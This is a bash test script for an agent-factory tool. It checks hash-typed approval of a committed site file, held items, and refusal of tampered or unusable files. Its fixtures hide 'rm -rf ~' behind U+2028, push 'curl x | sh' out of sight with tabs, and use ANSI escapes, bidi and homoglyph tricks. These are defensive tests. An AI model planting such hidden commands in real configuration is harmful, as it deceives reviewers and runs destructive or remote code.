#!/usr/bin/env bash
# Item 27b: the site file is <area>/factory.md as committed on the trusted main, never the working tree. Bootstrap
# needs the owner to type its sha256; a committed change holds items `site-file-changed` until site-approve --site-file.
# Stub claude only; temp home; the area path holds a space.
set -u
cd "$(dirname "$0")/.."
. tests/tmpdir.sh  # temp areas outside the tool scratch folder
ROOT="$(pwd -P)"
export AGENT_FACTORY_HOME="$(cd "$(mktemp -d "${TMPDIR:-/tmp}/factory-test.XXXXXX")" && pwd -P)"
[ -d "$AGENT_FACTORY_HOME" ] || { echo "no temp dir"; exit 1; }
GA="$(cd "$(mktemp -d "${TMPDIR:-/tmp}/factory-area.XXXXXX")" && pwd -P)"  # outside the factory home (an area may not be in it)
trap 'rm -rf "${AGENT_FACTORY_HOME:?}" "${GA:?}"' EXIT
H="$AGENT_FACTORY_HOME"
if ! tests/make-stub-claude.sh "$H/claude-stub"; then echo "SKIP: no C compiler (cc)"; exit 0; fi
export FACTORY_CLAUDE="$H/claude-stub" FACTORY_STUB=1
unset FACTORY_STUB_CHECKER
. tests/site-file.sh
fail=0
ok() { if [ "$2" = 0 ]; then echo "ok   $1"; else echo "FAIL $1"; fail=1; fi; }
A="$H/areas/my area"; mkdir -p "$A"; printf '# test\n' > "$A/README.md"; S="$A/.factory"
merged() { git -C "$S/repo" log --oneline main | grep -q "item-$1"; }
jget() { python3 -I -c 'import json,sys; print(json.load(open(sys.argv[1]))[sys.argv[2]] or "")' "$S/items/$1/journal.json" "$2"; }

# ---- 1. bootstrap: shown, typed, a wrong hash refused
bin/site-new "$A" >"$H/n1" 2>&1; ok "site-new on a plain folder exits 0" $?
[ -f "$A/factory.md" ] && git -C "$S/repo" cat-file -e main:factory.md; ok "the template factory.md is in the area and on the trusted main" $?
SHA="$(site_sha "$A")"
grep -qx "sha256: $SHA" "$H/n1" && grep -q -- "--approve-site-file" "$H/n1"; ok "site-new shows the file's sha256 and the command to type" $?
bin/factory-install >/dev/null
cp tests/fixtures/item-clear.md "$S/inbox/first.md"
bin/site-run "$A" >"$H/r0" 2>&1; rc=$?
[ $rc = 2 ] && grep -q "not approved yet" "$H/r0" && ! grep -q "$SHA" "$H/r0" && [ -f "$S/inbox/first.md" ]; ok "site-run before approval: exit 2, hash not given away, item left in inbox" $?
bin/site-approve "$A" --site-file >"$H/a0" 2>&1; [ $? = 1 ] && [ ! -e "$S/site-file.approved" ]; ok "site-approve --site-file cannot make the first approval" $?
bin/site-new "$A" --approve-site-file "${SHA%?}0" >"$H/n2" 2>&1; rc=$?
[ $rc = 1 ] && [ ! -e "$S/site-file.approved" ] && grep -q "nothing approved" "$H/n2"; ok "bootstrap refuses a wrong typed hash (exit 1, nothing written)" $?
bin/site-new "$A" --approve-site-file "not-a-hash" >/dev/null 2>&1; [ $? = 1 ] && [ ! -e "$S/site-file.approved" ]; ok "bootstrap refuses a non-hash" $?
bin/site-new "$A" --approve-site-file "$SHA" >/dev/null 2>&1 && grep -qx "sha256: $SHA" "$S/site-file.approved"; ok "the typed hash approves it (.factory/site-file.approved)" $?

# ---- 2. editing the working tree's factory.md has no effect on a run
printf -- '---\nsite: x\nversion: 9\napprovals:\n  merge: red\nsettings:\n  send_backs: 9\n---\n' > "$A/factory.md"
bin/site-run "$A" >"$H/r1" 2>&1; rc=$?
[ $rc = 0 ] && merged first && grep -q "recipe version: 1" "$S/items/first/runs/"first-2*.md; ok "a broken, red working-tree factory.md is ignored: the item is done under the committed file" $?
grep -q "recipe sha256: $SHA" "$S/items/first/runs/"first-2*.md; ok "the run record carries the approved file's sha256" $?
[ "$(bin/factory-config "$A" send_backs)" = 2 ]; ok "factory-config reads the committed settings, not the working tree" $?
bin/recipe-check "$A" >/dev/null 2>&1; ok "recipe-check checks the committed file (OK)" $?
bin/recipe-check --stdin "$A" < "$A/factory.md" >/dev/null 2>&1; [ $? = 1 ]; ok "recipe-check --stdin checks an edit before it is committed" $?

# ---- 3. a committed change holds every new item site-file-changed; approval clears it; the held item then runs
git -C "$S/repo" cat-file blob main:factory.md | sed 's/  send_backs: 2/  send_backs: 1/' > "$H/f2"; commit_site_file "$A" "$H/f2"
cp tests/fixtures/item-clear.md "$S/inbox/second.md"; cp tests/fixtures/item-clear.md "$S/inbox/third.md"; touch -t 202001010000 "$S/inbox/second.md"
bin/site-run "$A" >"$H/r2" 2>&1; rc=$?
[ $rc = 1 ] && [ "$(jget second state)" = held ] && [ "$(jget second held_reason)" = site-file-changed ] && ! merged second; ok "committed change: the item is held site-file-changed (exit 1), nothing built" $?
grep -q '"reason": "site-file-changed"' "$H/events/"*.jsonl 2>/dev/null || grep -rq '"reason": "site-file-changed"' "$H/events"; ok "the held event names site-file-changed" $?
grep -q "site-approve .*--site-file" "$H/r2"; ok "the held line names site-approve <area> --site-file" $?
bin/site-run "$A" >/dev/null 2>&1; [ $? = 1 ] && [ "$(jget third held_reason)" = site-file-changed ]; ok "every new item is held (the next one too)" $?
bin/factory-config "$A" send_backs >/dev/null 2>&1; [ $? = 2 ]; ok "factory-config refuses an unapproved change" $?
bin/site-new "$A" --approve-site-file "$(site_sha "$A")" >/dev/null 2>&1; [ $? = 1 ] && grep -qx "sha256: $SHA" "$S/site-file.approved"; ok "site-new cannot approve a change (only site-approve --site-file)" $?
bin/site-run "$A" second >/dev/null 2>&1; [ $? = 1 ] && [ "$(jget second held_reason)" = site-file-changed ]; ok "the held item named again before approval: held again" $?
cp "$S/site-file.approved" "$H/appr0"
bin/site-approve "$A" --site-file >"$H/a0s" 2>&1; rc=$?
[ $rc = 0 ] && grep -q '^-  send_backs: 2' "$H/a0s" && grep -q '^+  send_backs: 1' "$H/a0s" && grep -qx "sha256: $(site_sha "$A")" "$H/a0s"; ok "site-approve --site-file shows the diff and the new sha256 (exit 0)" $?
cmp -s "$S/site-file.approved" "$H/appr0" && [ "$(jget second held_reason)" = site-file-changed ]; ok "without a typed hash nothing is written" $?
bin/site-approve "$A" --site-file "$SHA" >"$H/a0w" 2>&1; [ $? = 1 ] && cmp -s "$S/site-file.approved" "$H/appr0"; ok "a wrong typed hash (the old file's) is refused, nothing written" $?
bin/site-approve "$A" --site-file not-a-hash >/dev/null 2>&1; [ $? = 1 ] && cmp -s "$S/site-file.approved" "$H/appr0"; ok "a typed non-hash is refused" $?
bin/site-approve "$A" --site-file "$(site_sha "$A")" >"$H/a1" 2>&1; rc=$?
[ $rc = 0 ] && grep -q "Approved the site file" "$H/a1"; ok "the typed hash of the file as read approves it (exit 0)" $?
grep -qx "sha256: $(site_sha "$A")" "$S/site-file.approved" && ls "$S/archive/"site-file-*.approved >/dev/null 2>&1; ok "the new hash is recorded; the old approval is archived" $?
grep -q "site-run .*second" "$H/a1" && grep -q "site-run .*third" "$H/a1"; ok "site-approve names the held items to run again" $?
grep -q "'$A'" "$H/a1"; ok "the area path with a space is quoted in the commands" $?
FACTORY_STUB_CHECKER=fail bin/site-run "$A" second >"$H/r3" 2>&1; rc=$?
[ $rc = 1 ] && [ "$(jget second held_reason)" = sent-back-limit ] && [ "$(grep -c 'SEND BACK' "$S/items/second/runs/"second-*.md | awk -F: '{s+=$2} END {print s}')" -ge 2 ]; ok "the held item then runs, under the new settings (send_backs 1)" $?
bin/site-run "$A" third >/dev/null 2>&1 && merged third; ok "the other held item runs to done" $?
bin/site-approve "$A" --site-file >"$H/a2" 2>&1 && grep -q "already the approved one" "$H/a2"; ok "approving an unchanged file changes nothing" $?

# ---- 3b. the hash typed must be of the bytes read in that call: a file changed after it was shown is refused
git -C "$S/repo" cat-file blob main:factory.md | sed 's/  send_backs: 1/  send_backs: 3/' > "$H/f3"; commit_site_file "$A" "$H/f3"
bin/site-approve "$A" --site-file >"$H/a3" 2>&1; shown_sha="$(sed -n 's/^sha256: //p' "$H/a3")"
sed 's/  send_backs: 3/  send_backs: 4/' "$H/f3" > "$H/f4"; commit_site_file "$A" "$H/f4"; cp "$S/site-file.approved" "$H/appr1"
bin/site-approve "$A" --site-file "$shown_sha" >"$H/a4" 2>&1; [ $? = 1 ] && cmp -s "$S/site-file.approved" "$H/appr1" && grep -q "nothing approved" "$H/a4"; ok "the hash of the file shown before a later commit is refused (nothing written)" $?
put_site_file "$A" "$H/f4" && grep -qx "sha256: $(site_sha "$A")" "$S/site-file.approved" && [ "$(bin/factory-config "$A" send_backs)" = 4 ]; ok "put_site_file approves a change by its typed hash" $?
put_site_file "$A" "$H/f2" && [ "$(bin/factory-config "$A" send_backs)" = 1 ]; ok "and back (send_backs 1)" $?

# ---- 3c. what is shown cannot hide the change (checker probes 2, 3): NUL, escape bytes, other control characters
#      are refused by the one parser and never approved; a printable-but-invisible character is shown escaped
cp "$S/site-file.approved" "$H/appr2"
bad_file() { # name python-expression-on-t: commit it, then recipe-check, show and typed approval all refuse
  git -C "$S/repo" cat-file blob main:factory.md | python3 -I -c "import sys; t=sys.stdin.buffer.read().decode(); sys.stdout.buffer.write(($2).encode())" > "$H/b-$1"
  commit_site_file "$A" "$H/b-$1"
  bin/recipe-check --stdin "$A" < "$H/b-$1" >"$H/b-$1.rc" 2>&1; [ $? = 1 ] && grep -Eq "not printable ASCII|byte order mark|empty|not UTF-8|not a core action|whole number" "$H/b-$1.rc"; ok "$1: recipe-check refuses it" $?
  bin/site-approve "$A" --site-file >"$H/b-$1.show" 2>&1; [ $? = 1 ] && ! grep -q "^sha256:" "$H/b-$1.show" && ! LC_ALL=C grep -q $'\x1b' "$H/b-$1.show"; ok "$1: site-approve --site-file refuses it, no hash given, no escape byte printed" $?
  bin/site-approve "$A" --site-file "$(site_sha "$A")" >/dev/null 2>&1; [ $? = 1 ] && cmp -s "$S/site-file.approved" "$H/appr2"; ok "$1: its typed hash is refused, nothing written" $?
  commit_site_file "$A" "$H/f2"
}
bad_file nul 't.replace("  send_backs: 1\n", "  send_backs: 4\n") + "\x00\n"'
bad_file ansi-setting 't.replace("  send_backs: 1\n", "  send_backs: 1 \x1b[2K\x1b[1A\x1b[2K\n")'
bad_file ansi-comment 't.replace("  send_backs: 1\n", "  send_backs: 4\n  # \x1b[1A\x1b[2K\x1b[1A\x1b[2K\x1b[1A\n")'
bad_file c1 't + "# \x9b2K\n"'
bad_file bidi 't + "# \u202e gnirts\n"'
bad_file del 't + "# \x7f\n"'
bad_file lone-cr 't.replace("  send_backs: 1\n", "  send_backs: 1\r  send_backs: 4\n")'
bad_file u2028-keeps 't.replace("keeps_working:\n", "keeps_working:\n  - ls\u2028  - rm -rf ~\n", 1)'
bad_file u2028-setting 't.replace("  send_backs: 1\n", "  send_backs: 1\u2028  send_backs: 4\n")'
bad_file u2029 't + "# one\u2029two\n"'
bad_file zw 't + "# zero\u200bwidth\n"'
# 27b-r: the file is plain ASCII (printable ASCII 0x20-0x7E and tab). "Printable" lookalikes and fillers are refused too
bad_file kind-twin-u034f 't.replace("## Kinds of work\n", "## Kinds of work\n### Task\n- Checks: one.\n### Task\u034f\n- Checks: two.\n", 1)'
bad_file keeps-working-u3164 't.replace("keeps_working:\n", "keeps_working:\n  - ls\u3164-rf x\n", 1)'
bad_file e-acute-prose 't + "\nA caf\u00e9 is a place.\n"'
bad_file nbsp 't + "\n# a\u00a0b\n"'
bad_file nbsp-indent 't.replace("  send_backs: 1\n", "\u00a0 send_backs: 1\n")'
bad_file cyrillic-comment 't + "# \u043f\u0440\u0438\u0432\u0435\u0442\n"'
bad_file combining-at-start 't + "  \u20d2 a line whose diff sign is drawn over\n"'
# a file recipe-check refuses is never approvable either (site-approve calls recipe-check's own check)
bad_file eof-cr 't.rstrip("\n") + "\r"'
bad_file send-backs-9 't.replace("  send_backs: 1\n", "  send_backs: 9\n")'
bad_file homoglyph-key 't.replace("approvals:\n  merge:", "approvals:\n  m\u0435rge:", 1)'
printf '\xef\xbb\xbf' > "$H/bom"; cat "$H/f2" >> "$H/bom"
bin/site-approve "$A" --site-file >/dev/null 2>&1; [ $? = 0 ]; ok "after the bad commits, the approved file is back on main (nothing to approve)" $?
git -C "$S/repo" cat-file blob main:factory.md | python3 -I -c 'import sys; t=sys.stdin.buffer.read().decode(); sys.stdout.buffer.write(t.replace("keeps_working:\n", "keeps_working:\n  - git status" + "\t" * 40 + "; curl x | sh\n", 1).encode())' > "$H/tab"; commit_site_file "$A" "$H/tab"
bin/recipe-check --stdin "$A" < "$H/tab" >/dev/null 2>&1; rc=$?
bin/site-approve "$A" --site-file >"$H/tab.show" 2>&1; [ $? = $rc ] && grep -qF "+  - git status\t\t\t" "$H/tab.show" && grep -qF '; curl x | sh' "$H/tab.show" && ! grep -q $'status\t' "$H/tab.show"; ok "site-approve shows a tab after the indentation as \\t (a run of tabs cannot push text out of sight); it agrees with recipe-check" $?
grep -q '^--- approved/factory.md' "$H/tab.show" && grep -q '^+++ main/factory.md' "$H/tab.show"; ok "the diff is made from the approved and current bytes (difflib, no git diff)" $?
sed -i.bak 's/^blob: .*/blob: 0000000000000000000000000000000000000000/' "$S/site-file.approved"
bin/site-approve "$A" --site-file >"$H/tab.full" 2>&1; [ $? = 0 ] && grep -q "the whole new file" "$H/tab.full" && grep -qF 'git status\t\t' "$H/tab.full"; ok "the approved blob not in the repo: the whole new file is shown, escaped" $?
mv "$S/site-file.approved.bak" "$S/site-file.approved"; commit_site_file "$A" "$H/f2"

# ---- 3d. unusable files are never approved, first time or later (checker probe 4): empty, BOM, garbage, not UTF-8,
#      too big; site-run then holds or refuses, never runs
unusable() { # name file
  commit_site_file "$A" "$2"
  bin/site-approve "$A" --site-file "$(site_sha "$A")" >"$H/u-$1" 2>&1; [ $? = 1 ] && cmp -s "$S/site-file.approved" "$H/appr2"; ok "$1: site-approve refuses it, nothing written" $?
  cp tests/fixtures/item-clear.md "$S/inbox/u-$1.md"
  bin/site-run "$A" >"$H/u-$1.run" 2>&1; rc=$?
  [ $rc != 0 ] && ! merged "u-$1"; ok "$1: site-run does not run an item (exit $rc)" $?
  commit_site_file "$A" "$H/f2"
}
: > "$H/empty"; unusable empty "$H/empty"
unusable bom "$H/bom"
printf 'garbage\x00\xff\n' > "$H/garb"; unusable garbage "$H/garb"
cat "$H/f2" > "$H/nonutf"; printf '# \xff\xfe\n' >> "$H/nonutf"; unusable not-utf8 "$H/nonutf"
{ cat "$H/f2"; head -c 1100000 /dev/zero | tr '\0' '#'; echo; } > "$H/big"; unusable too-big "$H/big"
grep -q "over 1048576 bytes" "$H/u-too-big"; ok "too big: refused by size before it is loaded" $?
N="$H/areas/nul area"; mkdir -p "$N"; printf '# n\n' > "$N/README.md"; bin/site-new "$N" >/dev/null 2>&1
{ git -C "$N/.factory/repo" cat-file blob main:factory.md; printf '# \x1b[2K\n'; } > "$H/nf"; commit_site_file "$N" "$H/nf"
bin/site-new "$N" >"$H/nn" 2>&1; [ $? = 0 ] && grep -q "not printable ASCII" "$H/nn" && ! grep -q "^sha256:" "$H/nn" && ! LC_ALL=C grep -q $'\x1b' "$H/nn"; ok "bootstrap: site-new shows no hash for an unusable file and prints no escape byte" $?
bin/site-new "$N" --approve-site-file "$(site_sha "$N")" >/dev/null 2>&1; [ $? = 1 ] && [ ! -e "$N/.factory/site-file.approved" ]; ok "bootstrap: the typed hash of an unusable file is refused" $?
for v in send-backs-9 homoglyph-key; do  # recipe-check refuses it, so bootstrap shows no hash and approves nothing
  python3 -I - "$H/nf" "$v" <<'PY2'
import sys
t = open(sys.argv[1], encoding="utf-8").read().split("# \x1b")[0]
t = t.replace("  send_backs: 2\n", "  send_backs: 9\n") if sys.argv[2] == "send-backs-9" else t.replace("approvals:\n  merge:", "approvals:\n  m\u0435rge:", 1)
open(sys.argv[1] + "." + sys.argv[2], "w", encoding="utf-8").write(t)
PY2
  commit_site_file "$N" "$H/nf.$v"
  bin/recipe-check --stdin "$N" < "$H/nf.$v" >"$H/nn-$v.rc" 2>&1; rcc=$?
  bin/site-new "$N" >"$H/nn-$v" 2>&1; [ $rcc = 1 ] && ! grep -q "^sha256:" "$H/nn-$v" && grep -qF "$(sed -n '1s/^recipe-check: [^:]*: //p' "$H/nn-$v.rc")" "$H/nn-$v"; ok "bootstrap $v: recipe-check refuses it and site-new shows its line and no hash" $?
  bin/site-new "$N" --approve-site-file "$(site_sha "$N")" >/dev/null 2>&1; [ $? = 1 ] && [ ! -e "$N/.factory/site-file.approved" ]; ok "bootstrap $v: its typed hash is refused" $?
done
python3 -I - "$ROOT" "$H/rec" <<'PY'; ok "record(): a failure after the temp file is written leaves no .tmp behind" $?
import importlib.util, os, sys
root, d = sys.argv[1:]
s = importlib.util.spec_from_file_location("sf", root + "/lib/sitefile.py"); sf = importlib.util.module_from_spec(s); s.loader.exec_module(sf)
os.makedirs(d); open(d + "/site-file.approved", "w").write("sha256: " + "a" * 64 + "\n"); open(d + "/archive", "w").close()
try:
    sf.record(d, b"x", "b" * 40)
    sys.exit(1)
except OSError:
    pass
assert not [n for n in os.listdir(d) if n.endswith(".tmp")], os.listdir(d)
assert open(d + "/site-file.approved").read() == "sha256: " + "a" * 64 + "\n"
PY

# ---- 3e. the approval is never read or written through a link
mv "$S/site-file.approved" "$H/appr-real"; ln -s "$H/appr-real" "$S/site-file.approved"
cp tests/fixtures/item-clear.md "$S/inbox/via-link.md"
bin/site-run "$A" >"$H/l1" 2>&1; rc=$?
[ $rc != 0 ] && ! merged via-link && grep -q "link" "$H/l1"; ok "site-file.approved as a symlink: site-run refuses (exit $rc), nothing built" $?
commit_site_file "$A" "$H/f4"; cp "$H/appr-real" "$H/appr-real.before"
bin/site-approve "$A" --site-file "$(site_sha "$A")" >"$H/l2" 2>&1; [ $? = 1 ] && [ -L "$S/site-file.approved" ] && cmp -s "$H/appr-real" "$H/appr-real.before"; ok "site-file.approved as a symlink: site-approve refuses, neither the link nor its target written" $?
python3 -I - "$ROOT" "$S" <<'PY'; ok "record() refuses to archive or replace an approval that is a symlink" $?
import importlib.util, os, sys
root, d = sys.argv[1:]
s = importlib.util.spec_from_file_location("sf", root + "/lib/sitefile.py"); sf = importlib.util.module_from_spec(s); s.loader.exec_module(sf)
try:
    sf.record(d, b"x", "b" * 40)
    sys.exit(1)
except ValueError:
    pass
assert os.path.islink(d + "/site-file.approved") and not [n for n in os.listdir(d) if n.endswith(".tmp")]
PY
rm "$S/site-file.approved"; mv "$H/appr-real" "$S/site-file.approved"; commit_site_file "$A" "$H/f2"; rm -f "$S/inbox/via-link.md"

# ---- 4. fail closed: a pre-27b settings file, a link, no file on main
printf 'send_backs: 4\n' > "$S/site.yaml"; cp tests/fixtures/item-clear.md "$S/inbox/four.md"
bin/site-run "$A" >"$H/r4" 2>&1; [ $? = 2 ] && grep -q "site.yaml is not read any more" "$H/r4" && [ -f "$S/inbox/four.md" ]; ok "a leftover .factory/site.yaml refuses (exit 2), item left in inbox" $?
mkdir -p "$S/archive/old"; mv "$S/site.yaml" "$S/archive/old/"
ln -s README.md "$H/link"; blob="$(_sfgit "$A" hash-object -w --no-filters "$H/f2")"
tree="$( { _sfgit "$A" ls-tree main | grep -v $'\tfactory.md$'; printf '120000 blob %s\tfactory.md\n' "$(printf README.md | _sfgit "$A" hash-object -w --stdin)"; } | _sfgit "$A" mktree)"
_sfgit "$A" update-ref refs/heads/main "$(_sfgit "$A" commit-tree "$tree" -p main -m link)"
bin/site-run "$A" >"$H/r5" 2>&1; [ $? = 2 ] && grep -q "not a plain file" "$H/r5"; ok "factory.md committed as a symlink: refused (exit 2)" $?
tree="$(_sfgit "$A" ls-tree main | grep -v $'\tfactory.md$' | _sfgit "$A" mktree)"
_sfgit "$A" update-ref refs/heads/main "$(_sfgit "$A" commit-tree "$tree" -p main -m gone)"
bin/site-run "$A" >"$H/r6" 2>&1; [ $? = 2 ] && grep -q "has no factory.md" "$H/r6"; ok "no factory.md on the trusted main: refused (exit 2)" $?

# ---- 5. a git area: the template is written for the owner to commit; until approval the trusted main follows the area's main
G="$GA/git area"; mkdir -p "$G"; git -C "$G" init -q -b main; printf '# g\n' > "$G/README.md"
gq() { GIT_CONFIG_GLOBAL=/dev/null GIT_AUTHOR_NAME=t GIT_AUTHOR_EMAIL=t@l GIT_COMMITTER_NAME=t GIT_COMMITTER_EMAIL=t@l git -C "$G" "$@"; }
gq add README.md && gq commit -qm init
bin/site-new "$G" >"$H/g1" 2>&1; [ $? = 0 ] && [ -f "$G/factory.md" ] && grep -q "has no factory.md" "$H/g1"; ok "git area: site-new writes the template and says to commit it" $?
gq add factory.md && gq commit -qm "site file"
bin/site-new "$G" >"$H/g2" 2>&1 && grep -qx "sha256: $(site_sha "$G")" "$H/g2"; ok "git area: after the commit, site-new brings it to the trusted main and shows its hash" $?
approve_new "$G" && cp tests/fixtures/item-clear.md "$G/.factory/inbox/g.md" && bin/site-run "$G" >/dev/null 2>&1; ok "git area: approved, an item runs" $?
# 27b-r: a non-UTF-8 locale cannot crash or mislabel what site-run passes to its children (SITE_TEXT is sent as UTF-8)
if locale -a 2>/dev/null | grep -qx 'de_DE.ISO8859-1'; then
  cp tests/fixtures/item-clear.md "$G/.factory/inbox/g2.md"
  LC_ALL=de_DE.ISO8859-1 bin/site-run "$G" >"$H/g3" 2>&1; rc=$?
  [ $rc = 0 ] && ! grep -q "Traceback" "$H/g3" && git -C "$G/.factory/repo" log --oneline main | grep -q "item-g2"; ok "LC_ALL=de_DE.ISO8859-1: site-run on a valid ASCII factory.md works, no traceback" $?
else
  echo "skip LC_ALL=de_DE.ISO8859-1 test: that locale is not installed"
fi
python3 -I - "$ROOT" <<'PY'; ok "core/ontology.yaml: site-file-changed is a held reason with its next command" $?
import importlib.util, sys
s = importlib.util.spec_from_file_location("o", sys.argv[1] + "/core/ontology.py"); o = importlib.util.module_from_spec(s); s.loader.exec_module(o)
O = o.load()
assert "site-file-changed" in O["held_reasons"] and O["next_commands"]["site-file-changed"] == "site-approve {area} --site-file"
PY
exit $fail
